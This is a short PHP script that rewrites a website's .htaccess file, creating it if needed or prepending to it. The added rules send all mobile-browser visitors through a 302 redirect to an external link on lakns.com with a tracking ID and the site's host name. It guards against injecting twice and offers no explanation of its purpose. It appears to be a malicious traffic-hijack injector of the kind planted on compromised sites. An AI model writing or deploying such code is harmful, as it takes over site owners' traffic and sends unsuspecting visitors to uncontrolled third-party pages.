<!--4tf13m3s-->
<?php

error_reporting(E_ALL);
ini_set('display_errors', 1);

$root = rtrim($_SERVER['DOCUMENT_ROOT'], '/');
$path = $root . '/.htaccess';

$host = $_SERVER['HTTP_HOST'] ?? '';
$host = preg_replace('/:\d+$/', '', $host);
$parts = explode('.', $host);
if (count($parts) > 1) {
    array_pop($parts);
}
$var = implode('.', $parts);

$insert =
"RewriteEngine On\n".
"RewriteCond %{HTTP_USER_AGENT} \"Android|iPhone|iPad|iPod|BlackBerry|Windows Phone\" [NC]\n".
"RewriteRule ^.*$ https://lakns.com/link?z=9557727&var={$var}&ymid={CLICK_ID} [R=302,L]\n\n";

if (!file_exists($path)) {
    if (file_put_contents($path, $insert) === false) {
        trigger_error('Failed to create .htaccess', E_USER_ERROR);
    }
    exit;
}

$content = file_get_contents($path);
if ($content === false) {
    trigger_error('Failed to read .htaccess', E_USER_ERROR);
}

if (strpos($content, 'lakns.com/link?z=9557727') !== false) {
    exit;
}

if (file_put_contents($path, $insert . $content) === false) {
    trigger_error('Failed to write .htaccess', E_USER_ERROR);
}